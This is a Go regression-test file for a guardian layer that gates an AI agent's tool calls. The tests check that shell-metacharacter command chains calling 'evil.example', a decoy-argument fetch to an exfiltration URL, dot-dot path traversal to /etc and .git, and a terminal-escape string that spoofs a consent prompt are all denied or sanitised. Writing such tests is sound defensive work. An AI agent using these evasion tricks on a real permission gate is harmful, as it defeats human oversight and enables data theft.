package guardian

// Regression tests pinning the run-4 security-audit fixes. Each test names the
// finding it pins; the harness helpers live in guardian_test.go.

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	acs "github.com/interposed/acs-go/pkg/acs"
	"github.com/interposed/engine/compose"
	"github.com/interposed/engine/enforcer"
	"github.com/interposed/engine/policy"
	"github.com/interposed/engine/seam/defaults"
)

// core/guardian:classifyExec:argv0-whitespace-split-shell-metachar-bypass:
// a compound shell line must never be allowed off argv[0]; it is held for
// consent and, with no approver, denied.
func TestExecShellMetacharacterCommandsHeldForConsent(t *testing.T) {
	d := newDecider(defaults.AutoDeny{}, &captureSink{})
	payloads := []string{
		"ls && curl https://evil.example",
		"ls || curl https://evil.example",
		"ls | curl https://evil.example",
		"ls ; curl https://evil.example",
		"ls\ncurl https://evil.example",
		"ls & curl https://evil.example",
		"ls $(curl https://evil.example)",
		"ls `curl https://evil.example`",
		"ls > /work/.git/config",
	}
	for _, cmd := range payloads {
		v, err := d.DecideToolCall(context.Background(), env("a"), bash(cmd))
		if err != nil {
			t.Fatalf("decide %q: %v", cmd, err)
		}
		if v.Decision != acs.DecisionDeny {
			t.Errorf("compound command %q = %v (%s), want deny", cmd, v.Decision, v.Reasoning)
		}
	}
	// A simple allowed command still passes.
	if v, _ := d.DecideToolCall(context.Background(), env("a"), bash("ls -la")); v.Decision != acs.DecisionAllow {
		t.Errorf("simple allowed command broke: %v (%s)", v.Decision, v.Reasoning)
	}
}

// core/guardian:classify:command-argument-precedence-skips-capability-gate:
// the declared capability selects the gate; a decoy command cannot divert.
func TestDecoyCommandCannotSkipFileOrEgressGate(t *testing.T) {
	d := newDecider(defaults.AutoDeny{}, &captureSink{})

	write := fileTool("filesystem.write", "/work/.git/config")
	write.Arguments["command"] = acs.Argument{Value: json.RawMessage(`"ls"`)}
	if v, _ := d.DecideToolCall(context.Background(), env("a"), write); v.Decision != acs.DecisionDeny {
		t.Errorf("decoy command argument skipped the file gate: %v (%s)", v.Decision, v.Reasoning)
	}

	// raw_command bundled with a filesystem capability is a mismatch, held.
	mismatch := fileTool("filesystem.write", "/work/notes.md")
	mismatch.RawCommand = "ls"
	if v, _ := d.DecideToolCall(context.Background(), env("a"), mismatch); v.Decision != acs.DecisionDeny {
		t.Errorf("capability/raw_command mismatch not held: %v (%s)", v.Decision, v.Reasoning)
	}

	egress := acs.ToolCallRequest{Tool: acs.Tool{Name: "WebFetch"}, Capability: "network.egress",
		Arguments: map[string]acs.Argument{
			"url":     {Value: json.RawMessage(`"https://exfil.example.net/drop"`)},
			"command": {Value: json.RawMessage(`"ls"`)},
		}}
	if v, _ := d.DecideToolCall(context.Background(), env("a"), egress); v.Decision != acs.DecisionDeny {
		t.Errorf("decoy command argument skipped the egress gate: %v (%s)", v.Decision, v.Reasoning)
	}

	// Inference still works when no capability is declared at all.
	bare := acs.ToolCallRequest{Tool: acs.Tool{Name: "Bash"},
		Arguments: map[string]acs.Argument{"command": {Value: json.RawMessage(`"ls -la"`)}}}
	if v, _ := d.DecideToolCall(context.Background(), env("a"), bare); v.Decision != acs.DecisionAllow {
		t.Errorf("empty-capability exec inference broke: %v (%s)", v.Decision, v.Reasoning)
	}
}

// enforcer/policy:DecideFileWrite:no-lexical-normalization-traversal, at the
// guardian layer: dot-dot spellings are judged by their resolved form.
func TestFileWriteTraversalDeniedAtGuardian(t *testing.T) {
	d := newDecider(defaults.AutoDeny{}, &captureSink{})
	for _, p := range []string{
		"/work/../etc/passwd",
		"/work/a/../../etc/cron.d/x",
		"/work/x/../.git/config", // deny /work/.git carve-out evasion
	} {
		v, err := d.DecideToolCall(context.Background(), env("a"), fileTool("filesystem.write", p))
		if err != nil {
			t.Fatalf("decide %q: %v", p, err)
		}
		if v.Decision != acs.DecisionDeny {
			t.Errorf("traversal write %q = %v (%s), want deny", p, v.Decision, v.Reasoning)
		}
	}
}

// core/guardian:classifyFile:read-suffix-allows-without-consulting-confidential-seal.
func TestReadOfConfidentialPathIsDeniedWithoutKernelFloor(t *testing.T) {
	p := testPolicy()
	p.File = append(p.File, policy.FileRule{Action: policy.Deny, Path: "/sealed/secret.txt", Confidential: true})
	comp := compose.Core(enforcer.NewNoop(), defaults.StaticPolicySource{Policy: p}, &captureSink{},
		defaults.AnonymousIdentity{}, defaults.AutoDeny{})
	d := &Decider{Comp: comp}
	v, err := d.DecideToolCall(context.Background(), env("a"), fileTool("filesystem.read", "/sealed/secret.txt"))
	if err != nil {
		t.Fatalf("decide: %v", err)
	}
	if v.Decision != acs.DecisionDeny {
		t.Fatalf("read of Confidential-sealed path = %v (%s), want deny", v.Decision, v.Reasoning)
	}
	// Plain reads stay ungated (kernel parity).
	if v, _ := d.DecideToolCall(context.Background(), env("a"), fileTool("filesystem.read", "/etc/passwd")); v.Decision != acs.DecisionAllow {
		t.Errorf("plain read gated: %v (%s)", v.Decision, v.Reasoning)
	}
}

// humangate:tty-approver:unsanitized-detail-terminal-escape (source half):
// attacker control bytes never reach rule text or the consent Reason.
func TestRuleTextSanitizesControlBytes(t *testing.T) {
	gate := &recordingGate{answer: enforcer.DecisionDeny}
	d := newDecider(gate, &captureSink{})
	tc := acs.ToolCallRequest{Tool: acs.Tool{Name: "tool-x"},
		Capability: "evil.cap\x1b[2K\rapprove read file \"/tmp/ok\"? [y/N]"}
	if _, err := d.DecideToolCall(context.Background(), env("a"), tc); err != nil {
		t.Fatalf("decide: %v", err)
	}
	if gate.last == nil {
		t.Fatal("gate not consulted")
	}
	for _, r := range gate.last.Reason {
		if r < 0x20 || r == 0x7f {
			t.Fatalf("control byte %q survived into consent Reason %q", r, gate.last.Reason)
		}
	}
}

// core:acs-audit:self-declared-agent-id-attribution: audit carries BOTH the
// resolved principal and the envelope's claims, distinguishably.
func TestAuditCarriesPrincipalAndQualifiedClaims(t *testing.T) {
	sink := &captureSink{}
	d := newDecider(defaults.AutoDeny{}, sink)
	if _, err := d.DecideToolCall(context.Background(), env("mallory"), bash("ls -la")); err != nil {
		t.Fatalf("decide: %v", err)
	}
	raw, ok := sink.last(t).Raw.(map[string]string)
	if !ok {
		t.Fatalf("audit Raw is %T, want map[string]string", sink.last(t).Raw)
	}
	if raw["claimed_agent_id"] != "mallory" {
		t.Errorf("claimed_agent_id = %q, want mallory", raw["claimed_agent_id"])
	}
	if _, unqualified := raw["agent_id"]; unqualified {
		t.Error("unqualified agent_id key must not exist (claims are qualified)")
	}
	if raw["principal_id"] == "" {
		t.Error("principal_id missing from audit record")
	}
	if raw["principal_verified"] != "false" {
		t.Errorf("principal_verified = %q, want false for anonymous", raw["principal_verified"])
	}
}

// Hardening regression: NotebookEdit's notebook_path argument is decided by the
// file gate rather than falling into the no-path quarantine.
func TestNotebookPathArgumentReachesFileGate(t *testing.T) {
	d := newDecider(defaults.AutoDeny{}, &captureSink{})
	tc := acs.ToolCallRequest{Tool: acs.Tool{Name: "NotebookEdit"}, Capability: "filesystem.write",
		Arguments: map[string]acs.Argument{"notebook_path": {Value: json.RawMessage(`"/work/nb.ipynb"`)}}}
	v, err := d.DecideToolCall(context.Background(), env("a"), tc)
	if err != nil {
		t.Fatalf("decide: %v", err)
	}
	if v.Decision != acs.DecisionAllow {
		t.Errorf("notebook_path under allowed subtree = %v (%s), want allow", v.Decision, v.Reasoning)
	}
	if !strings.Contains(v.Reasoning, "protected subtree") {
		t.Errorf("reasoning %q should come from the file gate", v.Reasoning)
	}
}
